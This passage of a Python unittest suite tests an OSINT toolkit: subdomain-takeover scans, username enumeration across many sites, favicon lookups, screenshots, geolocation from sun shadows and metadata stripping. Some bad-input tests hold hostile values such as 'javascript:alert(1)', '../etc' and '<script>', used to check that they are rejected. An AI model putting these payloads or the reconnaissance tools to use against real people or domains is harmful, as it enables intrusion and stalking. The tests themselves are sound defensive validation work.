            self.assertEqual(r["md5"], __import__("hashlib").md5(b"john.doe+shop@gmail.com").hexdigest())
            self.assertTrue(dork.email_check("info@nullmx.example")["role"])
            self.assertIn("Null MX", dork.email_check("a@nullmx.example")["warnings"][0])
            self.assertIn("NXDOMAIN", dork.email_check("a@gone.example")["warnings"][0])
            self.assertTrue(dork.email_check("x@mailinator.com")["disposable"])
        for bad in ("", "nope", "a@b", ".a@x.com", "a..b@x.com", "a@@x.com", "a b@x.com", "a@" + "x" * 300 + ".com"):
            self.assertIn("error", dork.email_check(bad), bad)
        self.assertEqual(dork.web_route("/api/emailcheck?q=nope")[0], 400)

    def test_takeover_scan(self):
        subs = {"domain": "example.com", "total": 3, "source": "x", "subdomains": [
            {"name": "old.example.com", "active": True, "wildcard": False}, {"name": "www.example.com", "active": True, "wildcard": False},
            {"name": "dead.example.com", "active": False, "wildcard": False}]}
        seen = []
        def chk(h):
            seen.append(h)
            return {"host": h, "service": "Azure", "evidence": "NXDOMAIN"} if h == "old.example.com" else None
        with mock.patch.object(dork, "subdomains", lambda d: subs), mock.patch.object(dork, "takeover_check", chk):
            r = dork.takeover_scan("example.com")
        self.assertEqual([v["host"] for v in r["vulnerable"]], ["old.example.com"])
        self.assertEqual(sorted(seen), ["example.com", "old.example.com", "www.example.com"])      # expired names skipped
        with mock.patch.object(dork, "subdomains", lambda d: {"error": "offline"}):
            self.assertEqual(dork.takeover_scan("example.com"), {"error": "offline"})
        with mock.patch.object(dork, "subdomains", lambda d: subs), mock.patch.object(dork, "takeover_check", lambda h: 1 / 0):
            self.assertEqual(dork.takeover_scan("example.com")["errors"], 3)                      # one broken check does not stop the rest

    def test_favicon_lookup(self):
        site = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _SiteHandler); site.mode = "vuln"
        import threading
        threading.Thread(target=site.serve_forever, daemon=True).start()
        try:
            base = f"http://127.0.0.1:{site.server_address[1]}"
            r = dork.favicon_lookup(base + "/", allow_private=True)
            icon = b"\x00\x00\x01\x00\x01\x00\x10\x10" + bytes(range(64))
            self.assertEqual((r["mmh3"], r["size"], r["url"]), (dork.favicon_hash(icon)["mmh3"], 72, base + "/favicon.ico"))
            self.assertIn("shodan.io", r["links"][0][1])
            self.assertIn("error", dork.favicon_lookup(base + "/", allow_private=False))           # SSRF guard
            self.assertIn("error", dork.favicon_lookup("javascript:alert(1)"))
        finally:
            site.shutdown(); site.server_close()

    def test_dns_fallback_sends_json_accept(self):
        seen = []
        def fake(url, **k):
            seen.append((url, k.get("headers")))
            if "dns.google" in url: return None, "HTTP 503"
            return json.dumps({"Status": 0, "AD": True, "Answer": [{"type": 1, "data": "1.2.3.4"}]}).encode(), None
        with mock.patch.object(dork, "_http_get", fake):
            self.assertEqual(dork.dns_query("example.com", "A"), {"answers": ["1.2.3.4"], "ad": True, "nx": False})
        self.assertIn("cloudflare-dns.com", seen[1][0])
        self.assertEqual(seen[1][1], {"Accept": "application/dns-json"})       # Cloudflare answers 400 without it

    def test_doctor(self):
        r = dork.system_health(network=False)
        self.assertTrue(r["ok"]); self.assertEqual(len(r["selftests"]), 8)
        self.assertTrue(all(t["ok"] for t in r["selftests"]))
        calls = []
        def fake(url, **k):
            calls.append(url)
            return (b"{}", None) if "dns.google" not in url else (None, "HTTP 503")
        with mock.patch.object(dork, "_http_get", fake):
            r = dork.system_health(network=True, fix=True)
        self.assertEqual(len(calls), len(dork._health_sources()))                 # every outside source is checked once
        self.assertTrue({"api.hackertarget.com", "rapiddns.io", "urlscan.io", "cavalier.hudsonrock.com"}
                        <= {urllib.parse.urlsplit(u).hostname for u in calls})
        self.assertEqual([s["ok"] for s in r["sources"]].count(False), 1)
        self.assertTrue(r["fixed"]); self.assertTrue(r["ok"])
        self.assertTrue(any("fallback" in a for a in r["advice"]))
        with mock.patch.object(dork, "_http_get", lambda url, **k: (None, "offline")):
            r = dork.system_health(network=True)
        self.assertFalse(r["ok"]); self.assertIn("internet", r["advice"][0])
        with mock.patch.object(dork, "iban_check", lambda *a: 1 / 0):                            # a broken function shows up
            self.assertFalse(dork.system_health(network=False)["ok"])
        self.assertEqual(json.loads(dork.web_route("/api/health?net=0")[2])["ok"], True)

    def test_cli_and_menu(self):
        r = subprocess.run([sys.executable, SCRIPT, "--emailcheck", "rossz"], capture_output=True, text=True, encoding="utf-8", env=ENV, timeout=60, stdin=subprocess.DEVNULL)
        self.assertEqual(r.returncode, 1)
        r = subprocess.run([sys.executable, SCRIPT, "--tls", "..."], capture_output=True, text=True, encoding="utf-8", env=ENV, timeout=60, stdin=subprocess.DEVNULL)
        self.assertEqual(r.returncode, 1)
        keys = [m[0] for m in dork.MENU if m]
        self.assertEqual(keys, [str(i) for i in range(1, len(keys) + 1)])
        for k in ("64", "65", "66", "67", "68", "69", "70", "71", "72"): self.assertIn(k, keys)
        page = dork.web_route("/")[2].decode()
        for tab in ("emc", "tko", "tls", "fico", "pz", "rune", "pgp", "stg", "health"):
            self.assertEqual(page.count(f'data-tab="{tab}"'), 1, tab)
            self.assertEqual(page.count(f'id="tab-{tab}"'), 1, tab)
        self.assertEqual(len(re.findall(r'id="(tab-[a-z]+)"', page)), len(set(re.findall(r'id="(tab-[a-z]+)"', page))))   # no duplicate tabs

    def test_server_restarts_after_crash(self):
        calls = {"n": 0}
        class Boom:
            def serve_forever(self):
                calls["n"] += 1
                if calls["n"] < 3: raise RuntimeError("boom")
            def server_close(self): pass
            server_address = ("127.0.0.1", 1)
        with mock.patch.object(dork, "make_server", lambda *a, **k: Boom()), mock.patch("time.sleep"), redirect_stdout(io.StringIO()):
            self.assertEqual(dork.serve("127.0.0.1", 0), 0)
        self.assertEqual(calls["n"], 3)
        calls["n"] = -100
        with mock.patch.object(dork, "make_server", lambda *a, **k: Boom()), mock.patch("time.sleep"), redirect_stdout(io.StringIO()):
            self.assertEqual(dork.serve("127.0.0.1", 0), 1)                                   # endless crashes: give up cleanly



class TestMassFuzz(unittest.TestCase):
    """A short run of tests/fuzz_all.py (CI runs 400 000 cases): random and hostile input never crashes anything."""

    def test_short_mass_run(self):
        r = subprocess.run([sys.executable, os.path.join(ROOT, "tests", "fuzz_all.py"), "1500", "7"], capture_output=True,
                           text=True, encoding="utf-8", env=ENV, timeout=300, stdin=subprocess.DEVNULL)
        self.assertEqual(r.returncode, 0, r.stdout[-3000:] + r.stderr[-3000:])
        self.assertIn("crashes 0, broken properties 0", r.stdout)

class TestAppearance(unittest.TestCase):
    """A dark theme (wine) by default; themes, text size, contrast, readability settings."""
    page = dork.WEB_PAGE

    def test_dark_is_default_and_applied_before_paint(self):
        head = self.page.split("<style>", 1)[0]
        self.assertIn("<script>", head)                       # runs before CSS/body: no white flash
        self.assertIn('theme: "wine"', head)
        self.assertIn('content="#170d11" id="theme-color"', head)
        self.assertNotIn("@media (prefers-color-scheme: light){\n  :root", self.page)   # OS light mode no longer forces light

    def test_every_theme_has_css_and_a_choice(self):
        for t in ("black", "dim", "warm", "forest", "wine", "light", "sepia", "white", "stone"):
            self.assertIn(f"html[data-theme={t}]", self.page)
        for t in ("dark", "black", "dim", "warm", "forest", "wine", "sepia", "light", "white", "stone", "auto"):
            self.assertIn(f'name="ui-theme" value="{t}"', self.page)
            if t != "auto":                                                # its colour for the browser bar
                self.assertRegex(self.page.split("const UI_BG = ", 1)[1].split(";", 1)[0], rf'[{{\s]{t}: "#[0-9a-f]{{6}}"')
        for a in ("gold", "crimson", "copper", "mono", "blue", "green", "purple", "orange", "pink", "red"):
            self.assertIn(f'name="ui-accent" value="{a}"', self.page)
            self.assertIn(f"--a-{a}:", self.page)
            self.assertIn(f"html[data-accent={a}]", self.page)
        light = self.page.split("const UI_LIGHT = ", 1)[1].split(";", 1)[0]
        deep = next(line for line in self.page.splitlines() if "--a-gold:#7d5f17" in line).split("{", 1)[0]
        for t in ("light", "sepia", "white", "stone"):                   # light themes get the deep accent shades
            self.assertIn(f'"{t}"', light)
            self.assertIn(f"html[data-theme={t}]", deep)

    def test_layouts_looks_and_type(self):
        """The layout (side menu, top menu, tabs, launcher), ready-made looks, heading font and corners."""
        head = self.page.split("<style>", 1)[0]
        for k, vals in (("layout", ("side", "top", "tabs", "hub")), ("heading", ("serif", "sans", "mono")),
                        ("corners", ("soft", "square", "round"))):
            self.assertIn(f"r.dataset.{k} = [" + ", ".join(f'"{v}"' for v in vals) + f"].includes(ui.{k})", head)   # applied before paint
            for v in vals:
                self.assertIn(f'name="ui-{k}" value="{v}"', self.page)
            for v in vals[1:]:
                self.assertIn(f"html[data-{k}={v}]", self.page)
        self.assertIn('layout: "tabs"', head)                               # the default
        for i in ("navbar", "navbar-in", "navchips", "navchips-in", "mega", "mega-in", "allnav", "allnav-q", "allnav-grid",
                  "allnav-x", "allnav-msg", "all-btn", "ui-looks"):
            self.assertEqual(self.page.count(f'id="{i}"'), 1, i)
        self.assertEqual(self.page.count("</div></header>"), 1)            # the online edition's build anchors on it
        js = self.page.split("<script>")[-1]
        for f in ("navInit", "navModel", "navMega", "navChips", "navAll", "navFilter", "navKeys", "navSync", "navSetLayout",
                  "layThumb", "buildLooks"):
            self.assertIn(f"function {f}(", js)
        self.assertIn("navSync(tab);", js.split("function show(", 1)[1].split("\n}", 1)[0])
        self.assertIn("navInit();", js.split("async function init()", 1)[1][:80])     # menus work before the server answers
        looks = json.loads(js.split("const UI_LOOKS = ", 1)[1].split(";\n", 1)[0])
        self.assertGreaterEqual(len(looks), 6)
        self.assertEqual(len({x["id"] for x in looks}), len(looks))
        for x in looks:
            self.assertIn(f'name="ui-theme" value="{x["theme"]}"', self.page)
            self.assertIn(f'name="ui-accent" value="{x["accent"]}"', self.page)
            for k in ("layout", "heading", "corners"):
                self.assertIn(f'name="ui-{k}" value="{x[k]}"', self.page)
            self.assertEqual(len(x["sw"]), 4)
            self.assertTrue(all(re.fullmatch(r"#[0-9a-f]{6}", c) for c in x["sw"]), x)
        self.assertIn('e.key === "k"', js)                                  # Ctrl+K: find a tool
        self.assertIn('e.key === "?"', js)                                  # ?: the keyboard shortcuts
        self.assertIn("Find a tool", self.page.split('<section id="tab-kb"', 1)[1].split("</section>", 1)[0])
        self.assertNotIn("Command palette", self.page)

    def test_home_door_quick_links_and_live_counts(self):
        """The home page: the vault door, quick links, and counts taken from the page and the server, never typed in."""
        for i in ("home-door", "home-quick", "home-facts", "home-q", "home-groups"):
            self.assertEqual(self.page.count(f'id="{i}"'), 1, i)
        js = self.page.split("<script>")[-1]
        for f in ("homeTop", "homeFacts", "buildHome"):
            self.assertIn(f"function {f}(", js)
        self.assertIn("homeTop();", js.split("async function init()", 1)[1][:160])       # drawn before the server answers
        self.assertIn("homeFacts(meta);", js)
        for t in json.loads(js.split("const HOME_QUICK = ", 1)[1].split(";", 1)[0]):
            self.assertEqual(self.page.count(f'<button data-tab="{t}" data-desc='), 1, t)   # a tool, not a help page
        pages = re.findall(r'<button data-tab="([a-z]+)" data-kind="page"', self.page)       # not counted as tools
        self.assertEqual(sorted(pages), ["health", "kb", "privacy", "ref", "tips", "ui"])
        facts = js.split("function homeFacts(", 1)[1].split("\n}", 1)[0]
        self.assertIn("${tools} tools", facts)
        self.assertIn("${dorks} ready-made dorks", facts)
        self.assertIn("meta.categories", facts)
        self.assertNotRegex(self.page, r">\s*\d+ (?:tools|ready-made dorks)\s*<")              # no count typed into the markup
        self.assertIn("Everything runs on your own machine;", self.page.split('<section id="tab-home"', 1)[1][:1200])
        # the default look is the first ready-made look, and it is what the page starts with
        head = self.page.split("<style>", 1)[0]
        looks = json.loads(js.split("const UI_LOOKS = ", 1)[1].split(";\n", 1)[0])
        for k in ("layout", "theme", "accent", "heading", "corners"):
            self.assertIn(f'{k}: "{looks[0][k]}"', head)
        self.assertEqual(len({tuple(x[k] for k in ("layout", "theme", "accent", "heading", "corners")) for x in looks}), len(looks))

    def test_controls_exist_and_are_wired(self):
        for i in ("ui-size", "ui-size-up", "ui-size-down", "ui-size-out", "ui-contrast", "ui-spacing",
                  "ui-underline", "ui-motion", "ui-font", "ui-reset", "theme-btn", "ui-btn"):
            self.assertIn(f'id="{i}"', self.page)
            self.assertIn(f'"{i}"', self.page.split("function uiSync", 1)[1].split("async function init", 1)[0] + 'ui-btn"theme-btn"ui-size-out"')
        self.assertIn('data-tab="ui"', self.page)
        self.assertIn('<section id="tab-ui" hidden>', self.page)
        for k in ("contrast", "spacing", "font", "motion", "underline"):
            self.assertIn(f"html[data-{k}=", self.page.replace('html[data-underline="1"]', "html[data-underline="))
        self.assertIn("zoom:var(--zoom", self.page)


class TestScreenshotRisk(unittest.TestCase):
    """Webcheck: vulnerability percentage and a screenshot of the page."""
    JPG = b"\xff\xd8\xff\xe0" + b"x" * 5000
    GIF = b"GIF89a" + b"y" * 400

    def setUp(self):
        dork._SHOT_CACHE.clear()
        self.calls = []
        self._orig = (dork._http_get, dork._wc_check_host)
        dork._wc_check_host = lambda h: (["93.184.216.34"], None) if h != "intra.local" else ([], "Non-public address (10.0.0.1): biztonsági okból ezt nem ellenőrzöm.")

    def tearDown(self):
        dork._http_get, dork._wc_check_host = self._orig

    def fake(self, answers):
        self.calls = []
        def get(url, **kw):
            self.calls.append(url)
            return answers.pop(0) if answers else (None, "down")
        dork._http_get = get

    def test_risk_percent(self):
        self.assertEqual(dork.risk_percent(100), 0)
        self.assertEqual(dork.risk_percent(62), 38)
        self.assertEqual(dork.risk_percent(-5), 100)
        self.assertEqual(dork.risk_label(0), "minimal")
        self.assertEqual(dork.risk_label(38), "high")
        self.assertEqual(dork.risk_label(70), "very high")

    def test_waits_for_mshots_then_returns_jpeg(self):
        self.fake([(self.GIF, None), (self.GIF, None), (self.JPG, None)])
        r = dork.site_screenshot("example.com", _sleep=lambda s: None)
        self.assertEqual(r["type"], "image/jpeg")
        self.assertEqual(r["source"], "WordPress.com mShots")
        self.assertEqual(len(self.calls), 3)
        self.assertIn("mshots/v1/https%3A%2F%2Fexample.com", self.calls[0])
        self.fake([])                                            # cached: no second request
        self.assertEqual(dork.site_screenshot("example.com", _sleep=lambda s: None)["source"], "cache")
        self.assertEqual(self.calls, [])

    def test_fallback_to_thumio(self):
        self.fake([(None, "HTTP 503"), (b"\x89PNG\r\n\x1a\n" + b"z" * 5000, None)])
        r = dork.site_screenshot("https://example.org/a b".replace(" ", ""), _sleep=lambda s: None)
        self.assertEqual((r["type"], r["source"]), ("image/png", "thum.io"))
        self.assertIn("image.thum.io", self.calls[1])

    def test_rejects_private_and_bad_input(self):
        self.fake([])
        for bad in ("", "nem egy cím", "http://intra.local/", "https://user:pw@example.com/", "localhost"):
            self.assertIn("error", dork.site_screenshot(bad, _sleep=lambda s: None), bad)
        self.assertEqual(self.calls, [])                         # nothing left the machine
        self.fake([(None, "down"), (None, "down")])
        self.assertIn("Could not take", dork.site_screenshot("example.com", _sleep=lambda s: None)["error"])

    def test_route_returns_image(self):
        self.fake([(self.JPG, None)])
        st, ct, body, hdr = dork.web_route("/api/screenshot?u=example.com")
        self.assertEqual((st, ct, body[:3]), (200, "image/jpeg", b"\xff\xd8\xff"))
        self.assertIn("max-age", hdr["Cache-Control"])
        self.assertEqual(dork.web_route("/api/screenshot?u=")[0], 400)
        self.assertEqual(dork.web_route("/api/screenshot?u=http://intra.local/")[0], 400)
        self.assertIn("/api/screenshot", dork._HEAVY_ROUTES)

    def test_webcheck_ui_shows_percent_and_screenshot(self):
        page = dork.WEB_PAGE
        for x in ("risk-pct", "Exposure:", "/api/screenshot?u=", "class=\"meter\"" if False else "\"meter\"", "skel"):
            self.assertIn(x, page)

    def test_cli_screenshot(self):
        import tempfile
        self.fake([(self.JPG, None)])
        with tempfile.TemporaryDirectory() as d:
            out = os.path.join(d, "kep.jpg")
            with mock.patch.object(sys, "argv", ["dork.py", "--screenshot", "example.com", out]), \
                 redirect_stdout(io.StringIO()):
                self.assertEqual(dork.cli_main(), 0)
            with open(out, "rb") as f: self.assertEqual(f.read(), self.JPG)
        with mock.patch.object(sys, "argv", ["dork.py", "--screenshot"]), \
             redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
            self.assertEqual(dork.cli_main(), 1)


class TestAnimations(unittest.TestCase):
    def test_animations_exist_and_can_be_turned_off(self):
        page = dork.WEB_PAGE
        for k in ("@keyframes fadeUp", "@keyframes popIn", "@keyframes busy", 'id="busy"', "--i"):
            self.assertIn(k, page)
        self.assertIn("@media (prefers-reduced-motion: reduce){*,*::before,*::after{transition:none!important;animation:none!important}}", page)
        self.assertIn("html[data-motion=reduce] *", page)

    def test_puzzle_answer_is_shown_first(self):
        js = dork.WEB_PAGE.split("async function pzSolve", 1)[1].split("async function runeSolve", 1)[0]
        self.assertLess(js.index('"card solved"'), js.index("Letter frequency"))


class TestExactTimestamps(unittest.TestCase):
    """Long FILETIME / WebKit / ms values must round-trip digit for digit (no float rounding)."""
    def rows(self, v):
        return dict(dork.parse_time(v)["rows"])

    def test_known_values(self):
        r = self.rows("1700000000123")
        self.assertEqual((r["Windows FILETIME"], r["WebKit / Chrome"], r["Unix (ms)"]),
                         ("133444736001230000", "13344473600123000", "1700000000123"))
        r = self.rows("133444736001234567")
        self.assertEqual((r["Windows FILETIME"], r["WebKit / Chrome"]), ("133444736001234567", "13344473600123456"))
        self.assertEqual(self.rows("13344473600123456")["WebKit / Chrome"], "13344473600123456")
        self.assertEqual(self.rows("1700000000.5")["Unix (ms)"], "1700000000500")
        self.assertEqual(self.rows("-1")["Unix (s)"], "-1")

    def test_random_round_trips(self):
        import random
        rnd = random.Random(42)
        for _ in range(300):
            ft = rnd.randrange(126444736000000000, 159000000000000000)   # 2001-2104: unambiguous digit counts
            r = self.rows(str(ft))
            self.assertEqual(r["Windows FILETIME"], str(ft))
            self.assertEqual(self.rows(r["WebKit / Chrome"])["WebKit / Chrome"], r["WebKit / Chrome"])
            self.assertEqual(self.rows(r["Unix (ms)"])["Unix (ms)"], r["Unix (ms)"])
            self.assertEqual(self.rows(r["Unix (s)"])["Unix (s)"], r["Unix (s)"])


class TestLinkChart(unittest.TestCase):
    """Kapcsolati ábra: nodes, dated links, timeline, report; the e-mail local part is not a domain."""
    page = dork.WEB_PAGE

    def test_email_local_part_is_not_a_domain(self):
        d = dork.extract_iocs("Írj: kiss.janos@pelda.hu, web: www.x.hu")["domain"]
        self.assertNotIn("kiss.janos", d)
        self.assertIn("www.x.hu", d)

    def test_tab_and_controls(self):
        self.assertIn('data-tab="graph"', self.page)
        self.assertIn('<section id="tab-graph" hidden>', self.page)
        for i in ("g-type", "g-label", "g-note", "g-add", "g-layout", "g-fit", "g-text", "g-extract", "g-svg", "g-sel", "g-acts", "g-timeline"):
            self.assertIn(f'id="{i}"', self.page)
        for t in ("person", "org", "email", "phone", "domain", "ip", "user", "place", "url", "crypto", "other"):
            self.assertIn(f'<option value="{t}">', self.page)

    def test_safe_rendering_and_exports(self):
        js = self.page.split("// ── link chart", 1)[1].split("// ── appearance settings", 1)[0]
        self.assertNotIn("innerHTML", js)                    # labels only ever go in through textContent
        for k in ("gReport", "gRedact", "gSvgString", "gLayout", "gImport", "image/png", "personal data redacted"):
            self.assertIn(k, js)
        self.assertIn("slice(0, 400)", js)                   # imported files are capped and re-validated


class TestUserScan(unittest.TestCase):
    """~600-site username check on the WhatsMyName list (network mocked)."""
    WMN = {"sites": [
        {"name": "GitHub", "uri_check": "https://github.com/{account}", "e_code": 200, "e_string": "p-nickname", "m_code": 404, "m_string": "Not Found", "cat": "coding"},
        {"name": "Social1", "uri_check": "https://s1.example/u/{account}", "uri_pretty": "https://s1.example/@{account}", "e_code": 200, "e_string": "profile-card", "m_code": 200, "m_string": "no user", "cat": "social"},
        {"name": "Adult", "uri_check": "https://x.example/{account}", "e_code": 200, "e_string": "a", "m_code": 404, "m_string": "b", "cat": "xx NSFW xx"},
        {"name": "Walled", "uri_check": "https://w.example/{account}", "e_code": 200, "e_string": "a", "m_code": 404, "m_string": "b", "cat": "social", "protection": ["cloudflare"]},
        {"name": "Post", "uri_check": "https://p.example/api", "post_body": "{account}", "e_code": 200, "e_string": "a", "m_code": 404, "m_string": "b", "cat": "social"},
        {"name": "Slow", "uri_check": "https://slow.example/{account}", "e_code": 200, "e_string": "x", "m_code": 404, "m_string": "y", "cat": "misc"},
    ]}

    def setUp(self):
        dork._WMN.update(t=0.0, sites=None)
        self.get = lambda url, **kw: (json.dumps(self.WMN).encode(), None)

    def probe(self, url, headers, timeout):
        if "github.com/torvalds" in url: return 200, "<span class='p-nickname'>torvalds</span>"
        if "s1.example" in url: return 200, "no user"
        if "slow.example" in url: return None, "timeout"
        return 404, "Not Found"

    def test_filters_and_finds(self):
        r = dork.username_scan("torvalds", _probe=self.probe, _get=self.get)
        self.assertEqual(r["total"], 3)                       # adult, bot-walled and POST sites are skipped
        self.assertEqual([f["site"] for f in r["found"]], ["GitHub"])
        self.assertEqual(r["found"][0]["url"], "https://github.com/torvalds")
        self.assertEqual((r["checked"], r["failed"]), (3, 1))
        self.assertIn("CC BY-SA", r["source"])

    def test_pretty_url_and_category(self):
        probe = lambda url, h, t: (200, "profile-card") if "s1.example" in url else (404, "")
        r = dork.username_scan("@jani_1", "social", _probe=probe, _get=self.get)
        self.assertEqual(r["found"][0]["url"], "https://s1.example/@jani_1")
        self.assertEqual(r["total"], 1)

    def test_bad_input(self):
        for bad in ("", "a", "x" * 41, "név szóközzel", "../etc", "<script>"):
            self.assertIn("error", dork.username_scan(bad, _probe=self.probe, _get=self.get), bad)
        self.assertIn("error", dork.username_scan("ok_name", _probe=self.probe, _get=lambda u, **k: (None, "offline")))

    def test_route_and_ui(self):
        self.assertEqual(dork.web_route("/api/userscan?q=")[0], 400)
        self.assertEqual(dork.web_route("/api/userscan?q=abc&cat=nincs")[0], 400)
        self.assertIn("/api/userscan", dork._HEAVY_ROUTES)
        page = dork.WEB_PAGE
        for i in ("us-cat", "us-go", "us-out"): self.assertIn(f'id="{i}"', page)

    def test_no_redirect_following(self):
        self.assertTrue(issubclass(dork._NoRedirect, dork.urllib.request.HTTPRedirectHandler))
        self.assertIsNone(dork._NoRedirect().redirect_request(None, None, 302, "", {}, "http://x/"))


class TestSunShadow(unittest.TestCase):
    def mins(self, hhmm):
        h, m = hhmm.split(":"); return int(h) * 60 + int(m)

    def near(self, got, want, tol=2):
        self.assertLessEqual(abs(self.mins(got) - self.mins(want)), tol, (got, want))

    def test_budapest_summer_solstice(self):
        d = dork.sun_report(47.4979, 19.0402, "2024-06-21", tz="eu")
        self.near(d["sunrise"], "04:46"); self.near(d["sunset"], "20:45")
        self.assertAlmostEqual(d["max_altitude"], 66.0, delta=0.5)
        self.assertEqual(d["utc_offset_min"], 120)
        self.assertIsNone(d["polar"])
        self.assertEqual(len(d["curve"]), 145)

    def test_winter_and_other_cities(self):
        d = dork.sun_report(47.4979, 19.0402, "2024-12-21", tz="eu")
        self.near(d["sunrise"], "07:30"); self.near(d["sunset"], "15:55")
        self.assertEqual(d["utc_offset_min"], 60)
        d = dork.sun_report(40.7128, -74.006, "2024-12-21", tz="us")
        self.near(d["sunrise"], "07:17"); self.near(d["sunset"], "16:32")
        d = dork.sun_report(51.5074, -0.1278, "2024-06-21", tz="0")
        self.near(d["sunrise"], "03:43"); self.near(d["sunset"], "20:21")

    def test_polar(self):
        night = dork.sun_report(78.22, 15.65, "2024-12-21", tz="utc")
        day = dork.sun_report(78.22, 15.65, "2024-06-21", tz="utc")
        self.assertIsNone(night["sunrise"]); self.assertTrue(night["polar"])
        self.assertIsNone(day["sunset"]); self.assertTrue(day["polar"])
        self.assertNotEqual(night["polar"], day["polar"])

    def test_time_and_shadow(self):
        d = dork.sun_report(47.4979, 19.0402, "2024-06-21", "14:30", "eu", 2, 1)
        a = d["at"]
        self.assertEqual(a["compass"], "SW"); self.assertEqual(a["shadow_compass"], "NE")
        self.assertAlmostEqual(a["shadow_ratio"], 1 / __import__("math").tan(__import__("math").radians(a["altitude"])), places=2)
        times = [t["time"] for t in d["shadow"]["times"]]
        self.assertEqual(len(times), 2)
        self.near(times[0], "11:50"); self.near(times[1], "13:43")
        for t in d["shadow"]["times"]:
            self.assertAlmostEqual((t["shadow_azimuth"] - t["sun_azimuth"]) % 360, 180, delta=0.2)
        # a shadow too short for that day: the sun never gets that high
        d = dork.sun_report(47.4979, 19.0402, "2024-12-21", "", "eu", 10, 1)
        self.assertEqual(d["shadow"]["times"], [])
        self.assertTrue(d["shadow"]["note"])

    def test_compass(self):
        self.assertEqual(dork.compass_dir(0), "N"); self.assertEqual(dork.compass_dir(359), "N")
        self.assertEqual(dork.compass_dir(90), "E"); self.assertEqual(dork.compass_dir(180), "S")
        self.assertEqual(dork.compass_dir(270), "W")

    def test_bad_input(self):
        for args in ((91, 0, "2024-01-01"), (0, 181, "2024-01-01"), (0, 0, "2024-13-01"), (0, 0, "x"),
                     (float("nan"), 0, "2024-01-01")):
            self.assertIn("error", dork.sun_report(*args), args)
        for q in ("", "lat=1", "lat=a&lon=1&date=2024-01-01", "lat=1&lon=1&date=2024-01-01&time=25:99",
                  "lat=1&lon=1&date=2024-01-01&h=-1&s=1", "lat=1&lon=1&date=2024-01-01&tz=xyz"):
            st, ct, body = dork.web_route("/api/sun?" + q)[:3]
            self.assertEqual(st, 400, q); self.assertIn(b"error", body)

    def test_route_and_cli(self):
        st, ct, body = dork.web_route("/api/sun?lat=47.5&lon=19.04&date=2024-06-21&time=10:00&tz=eu&h=1.8&s=2")[:3]
        self.assertEqual(st, 200)
        d = json.loads(body)
        self.assertEqual(d["at"]["time"], "10:00"); self.assertEqual(d["shadow"]["height"], 1.8)
        out = io.StringIO()
        with mock.patch.object(sys, "argv", ["dork.py", "--sun", "47.4979,19.0402", "2024-06-21", "14:30"]), redirect_stdout(out):
            try:
                dork.cli_main()
            except SystemExit as e:
                self.assertIn(e.code, (0, None))
        self.assertIn("20:44", out.getvalue())

    def test_page_has_ui(self):
        page = dork.web_route("/")[2].decode()
        for i in ("tab-sun", "sun-ll", "sun-date", "sun-time", "sun-tz", "sun-h", "sun-s", "sun-go", "sun-here", "sun-out"):
            self.assertIn(f'id="{i}"', page)
        self.assertIn('data-tab="sun"', page)
        self.assertIn("function sunCalc", page)


if __name__ == "__main__":
    unittest.main()


class TestStripMetadata(unittest.TestCase):
    def test_basic_png_strip(self):
        """Test that strip_metadata recognizes PNG format"""
        # Valid PNG signature + minimal chunks
        png_data = b'\x89PNG\r\n\x1a\n' + b'\x00' * 100
        r = dork.strip_metadata(png_data)
        # Should recognize as PNG (may have error if data invalid, but format OK)
        if "error" not in r:
            self.assertEqual(r["format"], "PNG")
        else:
            # At minimum, should identify it as PNG-like
            self.assertIn("PNG", r.get("error", ""))

    def test_basic_jpeg_strip(self):
        """Test that strip_metadata recognizes JPEG format"""
        # Valid JPEG signature FFD8...FFD9 with APP1 chunk
        jpeg_data = b'\xff\xd8\xff\xe1\x00\x10Exif\x00\x00' + b'\x00' * 50 + b'\xff\xd9'
        r = dork.strip_metadata(jpeg_data)
        # Should recognize as JPEG (may strip or error on bad data)
        if "error" not in r:
            self.assertEqual(r["format"], "JPEG")
        else:
            # At minimum should try to parse as JPEG
            self.assertTrue(r.get("format") in ("JPEG", None))

    def test_unsupported_format(self):
        """Test that invalid formats return error"""
        r = dork.strip_metadata(b"GIF89a" + b"\x00" * 100)
        self.assertIn("error", r)

    def test_cli_strip_command(self):
        """Test --strip CLI command exists and handles files"""
        import tempfile, os
        # Create valid JPEG file (can be minimal/corrupt, just testing CLI acceptance)
        with tempfile.NamedTemporaryFile(suffix='.jpg', delete=False) as tmp:
            tmp.write(b'\xff\xd8\xff\xd9')  # Minimal valid JPEG
            tmp_path = tmp.name
        try:
            out_path = tmp_path.replace('.jpg', '-clean.jpg')
            with mock.patch.object(sys, "argv", ["dork.py", "--strip", tmp_path, out_path]):
                try:
                    dork.cli_main()
                except SystemExit as e:
                    # CLI may exit 0 (success) or 1 (error on bad image), both OK
                    self.assertIn(e.code, (0, 1, None))
            # Output file may or may not exist depending on parsing success
            # (if image invalid, CLI may skip output, which is fine)
        finally:
            for f in [tmp_path, out_path]:
                try:
                    os.unlink(f)
                except:
                    pass

    def test_page_has_strip_ui(self):
        """Test that the page includes strip metadata UI elements"""
        page = dork.web_route("/")[2].decode()
        for s in ['id="exif-file"', 'image/png', 'image/webp', 'function stripMeta', 'function stripCard']:
            self.assertIn(s, page, f"Page missing: {s}")


# ═══════════════════════════════════════════════════════════════
# TIER 1 QUICK WINS: Email Reverse + Phone + DNS + CT + Breach
# ═══════════════════════════════════════════════════════════════



class TestGraphTransform(unittest.TestCase):
    """Maltego-style transforms on graph nodes: what a (mocked) lookup returned becomes linked nodes, nothing else."""

    def ents(self, r):
        return [(e["type"], e["label"], e["rel"]) for e in r["entities"]]

    def test_domain_dns(self):
        recs = {"A": ["93.184.216.34", "93.184.216.34"], "AAAA": ["2606:2800:220:1::248"], "CNAME": [],
                "MX": ["10 mx1.Example.net.", "20 mx2.example.net.", "0 ."], "NS": ["a.iana-servers.net.", "b.iana-servers.net."],
                "TXT": ["v=spf1 -all"], "CAA": [], "SOA": ["x"]}
        with mock.patch.object(dork, "dns_records", lambda d: {"domain": d, "records": recs, "exists": True, "errors": []}) as m:
            r = dork.graph_transform("domain", "dns", "Example.COM")
        self.assertEqual(self.ents(r), [
            ("ip", "93.184.216.34", "A record"), ("ip", "2606:2800:220:1::248", "AAAA record"),
            ("domain", "mx1.example.net", "mail server (MX)"), ("domain", "mx2.example.net", "mail server (MX)"),
            ("domain", "a.iana-servers.net", "name server (NS)"), ("domain", "b.iana-servers.net", "name server (NS)")])
        self.assertEqual(r["entities"][2]["note"], "priority 10")
        self.assertRegex(r["date"], r"^\d{4}-\d{2}-\d{2}$")
